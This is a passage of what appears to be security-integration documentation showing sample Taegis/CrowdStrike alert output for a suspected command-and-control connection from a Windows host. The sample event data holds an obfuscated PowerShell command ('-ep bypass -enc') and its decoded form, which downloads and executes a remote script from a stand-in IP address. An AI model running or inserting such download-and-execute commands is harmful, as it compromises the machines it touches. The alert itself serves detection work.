                        "normalizer": "crowdstrike-normalizer",
                        "processCorrelationID": {
                            "pid": "1214134645947",
                            "timewindow": "0"
                        },
                        "protocol": 6,
                        "resource_id": "event://priv:scwx.netflow:96072:1797377473000:e09cac25-e82f-5ecd-bafb-76fc60534eee",
                        "sensor_cpe": "cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*",
                        "sensor_id": "b54eb552a87346a79f2721f8e1278221",
                        "sensor_tenant": "00000000000000000000000000000004",
                        "sensor_type": "ENDPOINT_CROWD_STRIKE",
                        "source_address": "172.16.23.10",
                        "source_port": 41438,
                        "tenant_id": "96072",
                        "visibility": "PRIVATE"
                    },
                    "id": "event://priv:scwx.netflow:96072:1797377473000:e09cac25-e82f-5ecd-bafb-76fc60534eee"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688"
                        ],
                        "destination_address": "203.0.113.1",
                        "destination_port": 443,
                        "enrichSummary": "Netflow 172.16.23.10:53325.0 - 203.0.113.1:443.0 TCP",
                        "event_time_fidelity": "SECOND",
                        "event_time_usec": "1781541411000000",
                        "host_id": "b54eb552a87346a79f2721f8e1278221",
                        "ingest_time_usec": "1797377473135105",
                        "normalizer": "crowdstrike-normalizer",
                        "processCorrelationID": {
                            "pid": "1214134645947",
                            "timewindow": "0"
                        },
                        "protocol": 6,
                        "resource_id": "event://priv:scwx.netflow:96072:1797377473000:d676d89d-eeec-5ac8-8508-f343d032a61b",
                        "sensor_cpe": "cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*",
                        "sensor_id": "b54eb552a87346a79f2721f8e1278221",
                        "sensor_tenant": "00000000000000000000000000000004",
                        "sensor_type": "ENDPOINT_CROWD_STRIKE",
                        "source_address": "172.16.23.10",
                        "source_port": 53325,
                        "tenant_id": "96072",
                        "visibility": "PRIVATE"
                    },
                    "id": "event://priv:scwx.netflow:96072:1797377473000:d676d89d-eeec-5ac8-8508-f343d032a61b"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688"
                        ],
                        "destination_address": "203.0.113.1",
                        "destination_port": 443,
                        "enrichSummary": "Netflow 172.16.23.10:62481.0 - 203.0.113.1:443.0 TCP",
                        "event_time_fidelity": "SECOND",
                        "event_time_usec": "1774049367000000",
                        "host_id": "b54eb552a87346a79f2721f8e1278221",
                        "ingest_time_usec": "1797377473134890",
                        "normalizer": "crowdstrike-normalizer",
                        "processCorrelationID": {
                            "pid": "1214134645947",
                            "timewindow": "0"
                        },
                        "protocol": 6,
                        "resource_id": "event://priv:scwx.netflow:96072:1797377473000:61924eac-5760-5675-ae2c-861504867c35",
                        "sensor_cpe": "cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*",
                        "sensor_id": "b54eb552a87346a79f2721f8e1278221",
                        "sensor_tenant": "00000000000000000000000000000004",
                        "sensor_type": "ENDPOINT_CROWD_STRIKE",
                        "source_address": "172.16.23.10",
                        "source_port": 62481,
                        "tenant_id": "96072",
                        "visibility": "PRIVATE"
                    },
                    "id": "event://priv:scwx.netflow:96072:1797377473000:61924eac-5760-5675-ae2c-861504867c35"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688"
                        ],
                        "destination_address": "203.0.113.1",
                        "destination_port": 443,
                        "enrichSummary": "Netflow 172.16.23.10:11780.0 - 203.0.113.1:443.0 TCP",
                        "event_time_fidelity": "SECOND",
                        "event_time_usec": "1774308578000000",
                        "host_id": "b54eb552a87346a79f2721f8e1278221",
                        "ingest_time_usec": "1797377473134969",
                        "normalizer": "crowdstrike-normalizer",
                        "processCorrelationID": {
                            "pid": "1214134645947",
                            "timewindow": "0"
                        },
                        "protocol": 6,
                        "resource_id": "event://priv:scwx.netflow:96072:1797377473000:1c4ba437-38c3-5890-8df3-41bbfc055824",
                        "sensor_cpe": "cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*",
                        "sensor_id": "b54eb552a87346a79f2721f8e1278221",
                        "sensor_tenant": "00000000000000000000000000000004",
                        "sensor_type": "ENDPOINT_CROWD_STRIKE",
                        "source_address": "172.16.23.10",
                        "source_port": 11780,
                        "tenant_id": "96072",
                        "visibility": "PRIVATE"
                    },
                    "id": "event://priv:scwx.netflow:96072:1797377473000:1c4ba437-38c3-5890-8df3-41bbfc055824"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688"
                        ],
                        "destination_address": "203.0.113.1",
                        "destination_port": 443,
                        "enrichSummary": "Netflow 172.16.23.10:16336.0 - 203.0.113.1:443.0 TCP",
                        "event_time_fidelity": "SECOND",
                        "event_time_usec": "1774394984000000",
                        "host_id": "b54eb552a87346a79f2721f8e1278221",
                        "ingest_time_usec": "1797377473134989",
                        "normalizer": "crowdstrike-normalizer",
                        "processCorrelationID": {
                            "pid": "1214134645947",
                            "timewindow": "0"
                        },
                        "protocol": 6,
                        "resource_id": "event://priv:scwx.netflow:96072:1797377473000:d053ada3-f6b1-58ec-a9ae-f03035137fcd",
                        "sensor_cpe": "cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*",
                        "sensor_id": "b54eb552a87346a79f2721f8e1278221",
                        "sensor_tenant": "00000000000000000000000000000004",
                        "sensor_type": "ENDPOINT_CROWD_STRIKE",
                        "source_address": "172.16.23.10",
                        "source_port": 16336,
                        "tenant_id": "96072",
                        "visibility": "PRIVATE"
                    },
                    "id": "event://priv:scwx.netflow:96072:1797377473000:d053ada3-f6b1-58ec-a9ae-f03035137fcd"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688"
                        ],
                        "destination_address": "203.0.113.1",
                        "destination_port": 443,
                        "enrichSummary": "Netflow 172.16.23.10:44420.0 - 203.0.113.1:443.0 TCP",
                        "event_time_fidelity": "SECOND",
                        "event_time_usec": "1781282238000000",
                        "host_id": "b54eb552a87346a79f2721f8e1278221",
                        "ingest_time_usec": "1797377473135036",
                        "normalizer": "crowdstrike-normalizer",
                        "processCorrelationID": {
                            "pid": "1214134645947",
                            "timewindow": "0"
                        },
                        "protocol": 6,
                        "resource_id": "event://priv:scwx.netflow:96072:1797377473000:b11eddbd-0c24-5a0e-9a08-dd6c89cf894a",
                        "sensor_cpe": "cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*",
                        "sensor_id": "b54eb552a87346a79f2721f8e1278221",
                        "sensor_tenant": "00000000000000000000000000000004",
                        "sensor_type": "ENDPOINT_CROWD_STRIKE",
                        "source_address": "172.16.23.10",
                        "source_port": 44420,
                        "tenant_id": "96072",
                        "visibility": "PRIVATE"
                    },
                    "id": "event://priv:scwx.netflow:96072:1797377473000:b11eddbd-0c24-5a0e-9a08-dd6c89cf894a"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688"
                        ],
                        "destination_address": "203.0.113.1",
                        "destination_port": 443,
                        "enrichSummary": "Netflow 172.16.23.10:47454.0 - 203.0.113.1:443.0 TCP",
                        "event_time_fidelity": "SECOND",
                        "event_time_usec": "1781368625000000",
                        "host_id": "b54eb552a87346a79f2721f8e1278221",
                        "ingest_time_usec": "1797377473135059",
                        "normalizer": "crowdstrike-normalizer",
                        "processCorrelationID": {
                            "pid": "1214134645947",
                            "timewindow": "0"
                        },
                        "protocol": 6,
                        "resource_id": "event://priv:scwx.netflow:96072:1797377473000:0c0ef293-f706-585c-954d-7a2d0ea52499",
                        "sensor_cpe": "cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*",
                        "sensor_id": "b54eb552a87346a79f2721f8e1278221",
                        "sensor_tenant": "00000000000000000000000000000004",
                        "sensor_type": "ENDPOINT_CROWD_STRIKE",
                        "source_address": "172.16.23.10",
                        "source_port": 47454,
                        "tenant_id": "96072",
                        "visibility": "PRIVATE"
                    },
                    "id": "event://priv:scwx.netflow:96072:1797377473000:0c0ef293-f706-585c-954d-7a2d0ea52499"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688"
                        ],
                        "destination_address": "203.0.113.1",
                        "destination_port": 443,
                        "enrichSummary": "Netflow 172.16.23.10:50431.0 - 203.0.113.1:443.0 TCP",
                        "event_time_fidelity": "SECOND",
                        "event_time_usec": "1781455028000000",
                        "host_id": "b54eb552a87346a79f2721f8e1278221",
                        "ingest_time_usec": "1797377473135080",
                        "normalizer": "crowdstrike-normalizer",
                        "processCorrelationID": {
                            "pid": "1214134645947",
                            "timewindow": "0"
                        },
                        "protocol": 6,
                        "resource_id": "event://priv:scwx.netflow:96072:1797377473000:4f5f8e63-6882-5585-b59e-fb00e5e3d336",
                        "sensor_cpe": "cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*",
                        "sensor_id": "b54eb552a87346a79f2721f8e1278221",
                        "sensor_tenant": "00000000000000000000000000000004",
                        "sensor_type": "ENDPOINT_CROWD_STRIKE",
                        "source_address": "172.16.23.10",
                        "source_port": 50431,
                        "tenant_id": "96072",
                        "visibility": "PRIVATE"
                    },
                    "id": "event://priv:scwx.netflow:96072:1797377473000:4f5f8e63-6882-5585-b59e-fb00e5e3d336"
                }
            ],
            "id": "alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688",
            "investigation_ids": null,
            "metadata": {
                "confidence": 0.5,
                "created_at": {
                    "seconds": 1797377476
                },
                "creator": {
                    "detector": {
                        "detector_id": "app:event-filter:crowdstrike",
                        "version": "v0.1.38"
                    },
                    "rule": {
                        "rule_id": "6361b51a-133b-4e23-9912-93bc47535d00",
                        "version": "sha1=07b2c8824c9a6189646b7df13b0a553dc0acc63f-1793746323"
                    }
                },
                "description": "A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.",
                "engine": {
                    "name": "app:event-filter"
                },
                "severity": 0.6,
                "title": "A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree."
            },
            "resolution_reason": "",
            "sensor_types": [
                "ENDPOINT_CROWD_STRIKE"
            ],
            "status": "OPEN",
            "suppressed": false,
            "suppression_rules": null,
            "tenant_id": "96072",
            "url": "https://ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688"
        }
    }
}
```

#### Human Readable Output

>### Taegis Alerts
>
>|attack_technique_ids|entities|event_ids|id|metadata|sensor_types|status|suppressed|tenant_id|url|
>|---|---|---|---|---|---|---|---|---|---|
>| T1071 | entities: authDomainName:SCI,<br/>destIpAddress:203.0.113.1,<br/>domainName:SCI,<br/>fileName:powershell.exe,<br/>hostName:PCUS0201,<br/>hostNameAndHostId:PCUS0201:b54eb552a87346a79f2721f8e1278221,<br/>hostNameAndHostIpAddress:PCUS0201:172.16.23.10,<br/>ipAddress:172.16.23.10,<br/>ipAddress:203.0.113.1,<br/>md5:7353f60b1739074eb17c5f4dddefe239,<br/>processName:powershell.exe,<br/>programMd5:7353f60b1739074eb17c5f4dddefe239,<br/>sensorHostId:b54eb552a87346a79f2721f8e1278221,<br/>sensorId:b54eb552a87346a79f2721f8e1278221,<br/>sensorTenant:00000000000000000000000000000004,<br/>sensorType:ENDPOINT_CROWD_STRIKE,<br/>sha256:de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c,<br/>sourceHostName:PCUS0201,<br/>sourceIpAddress:172.16.23.10,<br/>sourceUserName:amanda.walters,<br/>userName:amanda.walters<br/>relationships: {'from_entity': 'hostName:PCUS0201', 'relationship': 'is', 'to_entity': 'ipAddress:172.16.23.10'},<br/>{'from_entity': 'hostName:PCUS0201', 'relationship': 'is', 'to_entity': 'sensorHostId:b54eb552a87346a79f2721f8e1278221'} | {'id': 'event://priv:scwx.thirdpartyalert:96072:1797376760000:61938090-a4f2-56e8-91d0-02f5766437a9', 'event_data': {'additional_destination_addresses': ['203.0.113.1', '203.0.113.1', '203.0.113.1', '203.0.113.1', '203.0.113.1', '203.0.113.1', '203.0.113.1', '203.0.113.1', '203.0.113.1'], 'additional_destination_ports': [443, 443, 443, 443, 443, 443, 443, 443, 443], 'additional_source_addresses': ['172.16.23.10', '172.16.23.10', '172.16.23.10', '172.16.23.10', '172.16.23.10', '172.16.23.10', '172.16.23.10', '172.16.23.10', '172.16.23.10'], 'additional_source_ports': [2463, 7141, 11780, 16336, 41438, 44420, 47454, 50431, 53325], 'alerts_resource_id': ['alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688'], 'confidence': '0.700000', 'destination_address': '203.0.113.1', 'destination_port': 443, 'domain_name': 'SCI', 'enrichSummary': 'A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.', 'event_time_fidelity': 'MILLI', 'event_time_usec': '1797376760000000', 'host_id': 'b54eb552a87346a79f2721f8e1278221', 'ingest': {'availability_time_usec': '1797377468000000', 'integration_id': ['261e1943-8191-461a-853a-b295d7895574'], 'normalizer_source': 'INTERNAL', 'product': {'category': ['ENDPOINT'], 'vendor': 'CROWDSTRIKE'}, 'transport': 'S3'}, 'ingest_time_usec': '1797377473135582', 'normalizer': 'crowdstrike-normalizer', 'ontology': 'Application Layer Protocol', 'original_data': '{"Tactic":"Command and Control","CustomerIdString":"00000000000000000000000000000004","EventType":"Event_ExternalApiEvent","ParentProcessId":"1214081161547","SourceVendors":"CrowdStrike","AggregateId":"aggind:b54eb552a87346a79f2721f8e1278221:1009317937674","UTCTimestamp":"1797376760","LogonDomain":"SCI","FalconHostLink":"https:<span>//</span>falcon.crowdstrike.com/activity-v2/detections/00000000000000000000000000000004:ind:b54eb552a87346a79f2721f8e1278221:1214134645947-10352-26431760?_cid\\u003dg03000v6rxhuvotfhkfel5qmyc3g4yji","CompositeId":"00000000000000000000000000000004:ind:b54eb552a87346a79f2721f8e1278221:1214134645947-10352-26431760","Name":"Suspicious Activity","SHA1String":"0000000000000000000000000000000000000000","SourceProducts":"Falcon Insight","ProcessEndTime":"0","PatternId":"10352","MitreAttack":[{"TacticID":"TA0011","Tactic":"Command and Control","TechniqueID":"T1071","PatternID":"10352","Technique":"Application Layer Protocol"}],"AgentId":"b54eb552a87346a79f2721f8e1278221","HasAgenticProcess":"false","ParentCommandLine":"C:\\\\Windows\\\\Explorer.EXE","ParentImageFilePath":"\\\\Device\\\\HarddiskVolume2\\\\Windows\\\\explorer.exe","DataDomains":"Endpoint","LocalIPv6":"","PatternDispositionFlags":{"BootupSafeguardEnabled":"false","QuarantineFile":"false","QuarantineMachine":"false","HandleOperationDowngraded":"false","Detect":"false","RegistryOperationBlocked":"false","KillParent":"false","ContainmentFileSystem":"false","Indicator":"false","FsOperationBlocked":"false","OperationBlocked":"false","SuspendParent":"false","SuspendProcess":"false","KillProcess":"true","ProcessBlocked":"false","BlockingUnsupportedOrDisabled":"false","PolicyDisabled":"true","KillActionFailed":"false","SensorOnly":"false","CriticalProcessDisabled":"false","KillSubProcess":"false","Rooting":"false","InddetMask":"false"},"Hostname":"PCUS0201","PatternDispositionDescription":"Detection, process would have been killed if related prevention policy setting was enabled.","PlatformName":"Windows","Nonce":"-4271153361294668106","Objective":"Contact Controlled Systems","ProcessStartTime":"1722864899","Technique":"Application Layer Protocol","cid":"00000000000000000000000000000004","eid":"118","Description":"A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.","FileName":"powershell.exe","ParentImageFileName":"explorer.exe","LocalIP":"172.16.23.10","PlatformId":"0","timestamp":"2026-12-15T23:19:20Z","FilePath":"\\\\Device\\\\HarddiskVolume2\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe","UserName":"amanda.walters","MD5String":"7353f60b1739074eb17c5f4dddefe239","SeverityName":"High","RiskScore":"64","Severity":"70","CloudIndicator":"false","PatternDispositionValue":"272","ExternalApiType":"Event_EppDetectionSummaryEvent","SHA256String":"de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c","NetworkAccesses":[{"AccessTimestamp":"1774049367","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"62481","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1774135762","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"2463","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1774222141","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"7141","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1774308578","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"11780","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1774394984","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"16336","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1781195803","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"41438","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1781282238","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"44420","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1781368625","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"47454","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1781455028","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"50431","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1781541411","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"53325","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"}],"CommandLine":"\\"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe\\" -ep bypass -enc SQBFAFgAIAAoACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAyADAALgA0ADIALgA5ADYALgA0ADkAOgA4ADAALwBwAHMAcgB1AG4AMgAuAHQAeAB0ACcAKQApAA\\u003d\\u003d","Type":"ldt","MACAddress":"06-3f-3f-ba-4c-c7","AgentIdString":"b54eb552a87346a79f2721f8e1278221","ProcessId":"1214134645947"}', 'protocol': 6, 'provider': 'Falcon', 'resource_id': 'event://priv:scwx.thirdpartyalert:96072:1797376760000:61938090-a4f2-56e8-91d0-02f5766437a9', 'sensor_cpe': 'cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*', 'sensor_event_id': 'aggind:b54eb552a87346a79f2721f8e1278221:1009317937674', 'sensor_id': 'b54eb552a87346a79f2721f8e1278221', 'sensor_tenant': '00000000000000000000000000000004', 'sensor_type': 'ENDPOINT_CROWD_STRIKE', 'severity': 'HIGH', 'source_address': '172.16.23.10', 'source_host': {'name': 'PCUS0201', 'original_name': 'PCUS0201'}, 'source_host_name': 'PCUS0201', 'source_material': ['https:<span>//</span>falcon.crowdstrike.com/activity-v2/detections/00000000000000000000000000000004:ind:b54eb552a87346a79f2721f8e1278221:1214134645947-10352-26431760?_cid=g03000v6rxhuvotfhkfel5qmyc3g4yji'], 'source_port': 62481, 'source_user_name': 'amanda.walters', 'source_users': [{'name': 'amanda.walters', 'original_name': 'amanda.walters'}], 'summary': 'A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.', 'tactic_ids': ['TA0011'], 'technique_ids': ['T1071'], 'tenant_id': '96072', 'title': 'A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.', 'user_principal_name': 'amanda.walters', 'user_principal_names': [{'name': 'amanda.walters', 'original_name': 'amanda.walters'}], 'vendor': 'CrowdStrike', 'vendor_severity': '70', 'visibility': 'PRIVATE'}},<br/>{'id': 'event://priv:scwx.process:96072:1797377473000:7ce10dcc-5d69-58c1-9054-b40ad20f7acd', 'event_data': {'alerts_resource_id': ['alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688', 'alert://priv:event-filter:96072:1797377774813:4ca2520a-a856-53f5-b605-f14cc30af7b0'], 'commandline': '"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -ep bypass -enc SQBFAFgAIAAoACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAyADAALgA0ADIALgA5ADYALgA0ADkAOgA4ADAALwBwAHMAcgB1AG4AMgAuAHQAeAB0ACcAKQApAA==', 'commandline_decoded': '"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -ep bypass -enc IEX ((New-Object Net.WebClient).DownloadString(\'http:<span>//</span>203.0.113.1:80/psrun2.txt\'))', 'commandline_decoder': ['Parsed Powershell encodedCommandDecoder'], 'enrichSummary': '"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -ep bypass -enc SQBFAFgAIAAoACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAyADAALgA0ADIALgA5ADYALgA0ADkAOgA4', 'event_time_fidelity': 'MILLI', 'event_time_usec': '1722864899000000', 'host_id': 'b54eb552a87346a79f2721f8e1278221', 'image_path': '\\Device\\HarddiskVolume2\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\\powershell.exe', 'ingest': {'availability_time_usec': '1797377468000000', 'integration_id': ['261e1943-8191-461a-853a-b295d7895574'], 'normalizer_source': 'INTERNAL', 'product': {'category': ['ENDPOINT'], 'vendor': 'CROWDSTRIKE'}, 'transport': 'S3'}, 'ingest_time_usec': '1797377473135597', 'normalizer': 'crowdstrike-normalizer', 'original_data': '{"Tactic":"Command and Control","CustomerIdString":"00000000000000000000000000000004","EventType":"Event_ExternalApiEvent","ParentProcessId":"1214081161547","SourceVendors":"CrowdStrike","AggregateId":"aggind:b54eb552a87346a79f2721f8e1278221:1009317937674","UTCTimestamp":"1797376760","LogonDomain":"SCI","FalconHostLink":"https:<span>//</span>falcon.crowdstrike.com/activity-v2/detections/00000000000000000000000000000004:ind:b54eb552a87346a79f2721f8e1278221:1214134645947-10352-26431760?_cid\\u003dg03000v6rxhuvotfhkfel5qmyc3g4yji","CompositeId":"00000000000000000000000000000004:ind:b54eb552a87346a79f2721f8e1278221:1214134645947-10352-26431760","Name":"Suspicious Activity","SHA1String":"0000000000000000000000000000000000000000","SourceProducts":"Falcon Insight","ProcessEndTime":"0","PatternId":"10352","MitreAttack":[{"TacticID":"TA0011","Tactic":"Command and Control","TechniqueID":"T1071","PatternID":"10352","Technique":"Application Layer Protocol"}],"AgentId":"b54eb552a87346a79f2721f8e1278221","HasAgenticProcess":"false","ParentCommandLine":"C:\\\\Windows\\\\Explorer.EXE","ParentImageFilePath":"\\\\Device\\\\HarddiskVolume2\\\\Windows\\\\explorer.exe","DataDomains":"Endpoint","LocalIPv6":"","PatternDispositionFlags":{"BootupSafeguardEnabled":"false","QuarantineFile":"false","QuarantineMachine":"false","HandleOperationDowngraded":"false","Detect":"false","RegistryOperationBlocked":"false","KillParent":"false","ContainmentFileSystem":"false","Indicator":"false","FsOperationBlocked":"false","OperationBlocked":"false","SuspendParent":"false","SuspendProcess":"false","KillProcess":"true","ProcessBlocked":"false","BlockingUnsupportedOrDisabled":"false","PolicyDisabled":"true","KillActionFailed":"false","SensorOnly":"false","CriticalProcessDisabled":"false","KillSubProcess":"false","Rooting":"false","InddetMask":"false"},"Hostname":"PCUS0201","PatternDispositionDescription":"Detection, process would have been killed if related prevention policy setting was enabled.","PlatformName":"Windows","Nonce":"-4271153361294668106","Objective":"Contact Controlled Systems","ProcessStartTime":"1722864899","Technique":"Application Layer Protocol","cid":"00000000000000000000000000000004","eid":"118","Description":"A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.","FileName":"powershell.exe","ParentImageFileName":"explorer.exe","LocalIP":"172.16.23.10","PlatformId":"0","timestamp":"2026-12-15T23:19:20Z","FilePath":"\\\\Device\\\\HarddiskVolume2\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe","UserName":"amanda.walters","MD5String":"7353f60b1739074eb17c5f4dddefe239","SeverityName":"High","RiskScore":"64","Severity":"70","CloudIndicator":"false","PatternDispositionValue":"272","ExternalApiType":"Event_EppDetectionSummaryEvent","SHA256String":"de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c","NetworkAccesses":[{"AccessTimestamp":"1774049367","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"62481","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1774135762","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"2463","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1774222141","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"7141","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1774308578","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"11780","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1774394984","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"16336","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1781195803","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"41438","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1781282238","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"44420","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1781368625","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"47454","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1781455028","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"50431","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"},{"AccessTimestamp":"1781541411","RemoteAddress":"203.0.113.1","LocalAddress":"172.16.23.10","LocalPort":"53325","RemotePort":"443","IsIPV6":"false","Protocol":"TCP","AccessType":"0"}],"CommandLine":"\\"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe\\" -ep bypass -enc SQBFAFgAIAAoACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAyADAALgA0ADIALgA5ADYALgA0ADkAOgA4ADAALwBwAHMAcgB1AG4AMgAuAHQAeAB0ACcAKQApAA\\u003d\\u003d","Type":"ldt","MACAddress":"06-3f-3f-ba-4c-c7","AgentIdString":"b54eb552a87346a79f2721f8e1278221","ProcessId":"1214134645947"}', 'parent_image_path': '\\Device\\HarddiskVolume2\\Windows\\explorer.exe', 'parent_process_correlation_id': 'b54eb552a87346a79f2721f8e1278221:1214081161547', 'parent_process_id': '1214081161547', 'process_correlation_id': 'b54eb552a87346a79f2721f8e1278221:1214134645947', 'process_create_time_usec': '1722864899000000', 'process_id': '1214134645947', 'process_timewindow': '1722864899', 'program_hash': {'md5': '7353f60b1739074eb17c5f4dddefe239', 'sha256': 'de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c'}, 'resource_id': 'event://priv:scwx.process:96072:1797377473000:7ce10dcc-5d69-58c1-9054-b40ad20f7acd', 'sensor_cpe': 'cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*', 'sensor_event_id': 'aggind:b54eb552a87346a79f2721f8e1278221:1009317937674', 'sensor_id': 'b54eb552a87346a79f2721f8e1278221', 'sensor_tenant': '00000000000000000000000000000004', 'sensor_type': 'ENDPOINT_CROWD_STRIKE', 